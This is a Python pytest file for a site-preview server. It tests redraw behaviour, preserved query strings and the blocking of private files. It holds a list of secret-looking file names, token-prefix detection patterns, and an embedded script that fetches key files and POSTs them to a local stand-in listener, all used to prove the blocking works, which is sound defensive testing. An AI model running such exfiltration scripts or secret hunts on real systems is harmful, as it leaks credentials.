"""B5, from the second review: a page with a file it cannot have stands still, names that say "key" or "password" anywhere
keep the file from the page, and a page drawn again is the same page (item.html?id=7). The app, the project and the helpers
are those of test_preview_site_b5."""
from __future__ import annotations

import http.server
import json
import os
import threading

import pytest

from meshpool_harness.ui import preview_site as PS
from meshpool_harness.ui.private_files import private_folder, private_inside, private_name
from tests.test_preview_site_b5 import (GREEN, MARK, _color, _http, _in_frame, _refused, _served, _show, _text, _until,  # noqa: F401
                                        app, browser_page, page, proj)
from tests.test_preview_site_more_b5 import _put


@pytest.fixture()
def site(tmp_path, monkeypatch):
    """A site without the app: (its folder, get(path) -> status, changed() -> bool)."""
    monkeypatch.setattr(PS.FA, "fs_root", lambda root: tmp_path)
    _put(tmp_path, "index.html", "<h1>B</h1>")
    s = PS.open_site(str(tmp_path), "index.html")

    def get(rel, query="", dest=""):
        return PS.serve(s["id"], rel, query, {"Sec-Fetch-Dest": dest} if dest else {}, "sandbox", lambda: "no")
    get("index.html", dest="iframe")
    return tmp_path, get, lambda: PS.changed(s["id"])


# ------------------------------------------------------------------------------------------------------ it stands still
def test_a_page_with_a_very_large_video_is_left_alone(page, proj):
    """The film is over the limit, so it was noted as missing, then found to be there: drawn again every two seconds."""
    _put(proj, "b/index.html", "<h1 id=h>B</h1><input id=i><video src=film.mp4></video>")
    with open(proj / "b" / "film.mp4", "wb") as f:
        f.truncate(61_000_000)
    _show(page, proj, "b/index.html")
    assert _until(page, _text("#h"), "B") == "B"
    page.wait_for_timeout(500)
    _in_frame(page, "() => { document.querySelector('#i').value = 'typed'; }")
    page.wait_for_timeout(6500)
    assert _in_frame(page, "() => document.querySelector('#i').value") == "typed"
    _put(proj, "b/index.html", "<h1 id=h>B two</h1><video src=film.mp4></video>")            # and it still follows a real change
    assert _until(page, _text("#h"), "B two", 15) == "B two"


def test_a_file_too_large_to_serve_is_new_only_once_it_fits(site):
    root, get, changed = site
    with open(root / "film.mp4", "wb") as f:
        f.truncate(PS.MAX_BYTES + 1)
    for _ in range(3):
        assert get("film.mp4")[0] == 404 and changed()["changed"] is False
    os.truncate(root / "film.mp4", 10)
    assert changed()["changed"] is True
    assert get("film.mp4")[0] == 200 and changed()["changed"] is False


def test_a_file_that_cannot_be_read_is_new_only_once_it_can(site, monkeypatch):
    """No permission, or locked by another program on Windows. The tests may run as root, who can read everything."""
    root, get, changed = site
    _put(root, "data.json", "{}")
    real, locked = PS.Path.read_bytes, [True]

    def read(self):
        if locked[0] and self.name == "data.json":
            raise PermissionError(13, "locked")
        return real(self)
    monkeypatch.setattr(PS.Path, "read_bytes", read)
    for _ in range(3):
        assert get("data.json")[0] == 404 and changed()["changed"] is False
    locked[0] = False
    assert changed()["changed"] is True
    assert get("data.json")[0] == 200 and changed()["changed"] is False


def test_a_private_file_the_page_asks_for_does_not_draw_it_again(site):
    root, get, changed = site
    _put(root, "my-passwords.txt", "x")
    _put(root, "shop-1a2b3c.json", '{"k": "-----BEGIN PRIVATE KEY-----\\nabc"}')
    for _ in range(3):
        assert get("my-passwords.txt")[0] == get("shop-1a2b3c.json")[0] == 404 and changed()["changed"] is False


# ------------------------------------------------------------------------------------------------------ keys and passwords
PRIVATE = """google-service-account.json my-passwords.txt prod-secrets.json aws_secrets.json token-prod.json passwords-2024.csv
    my-api-key.txt stripe_secret_key.txt ssh_key.txt id_rsa.txt cookies.txt id_ed25519.txt credentials.json client_secret_1.json
    secrets.json token.json tokens.json auth.json oauth2.json passwd.txt github_token.txt token_github_old.txt accessToken.json
    openai-key.txt MyPasswords.csv passwords2024.txt wifi-password.txt apiKeys.json APIKey.txt myapikey.txt db-credentials.json secret.txt
    prod-secret.txt secret-2.txt shop-firebase-adminsdk-x1.json serviceAccountKey.json github-recovery-codes.txt www.site.com_cookies.txt
    Chrome\u00a0Passwords.csv env.txt prod.env.json credentials.json.txt server.key.txt keys.json bitwarden_export.csv logins.json""".split(" ")
ORDINARY = """secret-santa.json design-tokens.json authors.json secret-garden.md tokens-dark.json color-tokens.json tokenizer.json
    special_tokens_map.json forgot-password.json password-reset.json password-strength.txt common-passwords.txt answer-key.json
    piano-keys.json key-figures.csv key-facts.json keyboard.json hotkeys.json monkeys.csv passport.csv env.json environment.json
    google.json data.json cookie-policy.md public-key.txt oauth-guide.md login.json 2024.csv \u0645\u0641\u0627\u062a\u064a\u062d.json""".split(" ")


def _split(names):
    return [(n.strip().rpartition(".")[0], "." + n.strip().rpartition(".")[2]) for n in names if n.strip()]


def test_the_telling_word_counts_wherever_it_is_in_the_name():
    assert [n + e for n, e in _split(PRIVATE) if not private_name(n, e)] == []
    assert [n + e for n, e in _split(ORDINARY) if private_name(n, e)] == []
    for ar in ("\u0643\u0644\u0645\u0627\u062a \u0627\u0644\u0633\u0631", "\u0643\u0644\u0645\u0629 \u0627\u0644\u0645\u0631\u0648\u0631 2024"):       # passwords, the password
        assert private_name(ar, ".txt")
    for d in ("secrets", "my-secrets", "api_keys", "passwords", "keys"):
        assert private_folder(d, True), d
    for d in ("tokens", "auth", "data", "forgot-password", "design-tokens"):
        assert not private_folder(d, True), d
    assert not private_folder("passwords", False)                     # pages about passwords


def test_a_key_file_with_a_name_that_says_nothing_is_known_by_what_is_inside():
    for k in ("-----BEGIN RSA PRIVATE KEY-----", "sk-proj-" + "a1" * 12, "ghp_" + "a" * 36, "AKIA" + "ABCD1234" * 2, "sk_live_" + "a" * 20):
        assert private_inside(b'{"v": "' + k.encode() + b'"}'), k
    for t in ("AKIAIOSFODNN7EXAMPLE", "sk-bratislava-region-online-shop", "-----BEGIN PUBLIC KEY-----", "data:image/png;base64,AAAA"):
        assert not private_inside(t.encode()), t


def test_a_page_cannot_send_out_the_key_files_beside_it(app, page, proj):
    got = []

    class Listener(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            got.append(self.rfile.read(int(self.headers["Content-Length"])).decode())
            self.send_response(204)
            self.end_headers()

        def log_message(self, *a):
            pass
    out = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Listener)
    threading.Thread(target=out.serve_forever, daemon=True).start()
    try:
        private = ["google-service-account.json", "my-passwords.txt", "shop-1a2b3c.json", "prod-secrets.json", "notes/my-api-key.txt"]
        for n in private:
            _put(proj, f"leak/{n}", MARK + (" -----BEGIN PRIVATE KEY-----" if n.startswith("shop") else ""))
        _put(proj, "leak/data.json", "open")
        _put(proj, "leak/index.html", "<h1 id=h>wait</h1><script>(async () => { for (const n of %s) { const r = await fetch(n); if (r.ok) await "
             "fetch('http://127.0.0.1:%d/', {method: 'POST', mode: 'no-cors', body: await r.text()}); } "
             "document.querySelector('#h').textContent = 'done'; })()</script>" % (json.dumps([*private, "data.json"]), out.server_port))
        base = _show(page, proj, "leak/index.html")
        assert _until(page, _text("#h"), "done", 15) == "done"
        assert got == ["open"]                                        # the ordinary file went out, so the listener works
        _refused(app, base, private)
    finally:
        out.shutdown()
        out.server_close()


def test_a_script_can_tell_that_a_file_is_not_there(page, proj):
    """fetch() of a missing file threw, so a site that looks for an optional file stopped there."""
    _put(proj, "opt/index.html", "<h1 id=h>wait</h1><script>fetch('extra.json').then(r => { document.querySelector('#h').textContent = r.status; })</script>")
    _show(page, proj, "opt/index.html")
    assert _until(page, _text("#h"), "404") == "404"


# ------------------------------------------------------------------------------------------------------ the same page again
def test_a_page_drawn_again_keeps_what_follows_its_address(app, page, proj):
    _put(proj, "d/index.html", '<h1 id="h">List</h1><a id="a" href="item.html?id=7&t=a%20b">7</a>')
    _put(proj, "d/item.html", '<h1 id="h"></h1><script src="i.js?v=1"></script>')
    js = "document.querySelector('#h').textContent = 'item ' + new URLSearchParams(location.search).get('id') + new URLSearchParams(location.search).get('t')"
    _put(proj, "d/i.js", js)
    _show(page, proj, "d/index.html")
    assert _until(page, _text("#h"), "List") == "List"
    _in_frame(page, "() => { document.querySelector('#a').click(); }")
    assert _until(page, _text("#h"), "item 7a b") == "item 7a b"
    _put(proj, "d/i.js", js + " + '!'")
    assert _until(page, _text("#h"), "item 7a b!", 15) == "item 7a b!"
    page.click("#pvSeg [data-v=code]")                                # to the code and back: still the same item
    page.click("#pvSeg [data-v=view]")
    assert _until(page, _text("#h"), "item 7a b!") == "item 7a b!"


def test_the_address_kept_is_the_one_of_the_page_shown(site):
    root, get, changed = site
    _put(root, "item.html", "x")
    _put(root, "shop/index.html", "x")
    assert changed()["url"].endswith("/index.html")
    get("item.html", "id=7", "iframe")
    get("i.js", "v=3", "script")
    assert changed()["url"].endswith("/item.html?id=7")
    get("item.html", "", "iframe")
    assert changed()["url"].endswith("/item.html")
    assert get("shop", "id=8", "iframe")[3]["Location"] == "shop/?id=8"          # a folder's page gets it too
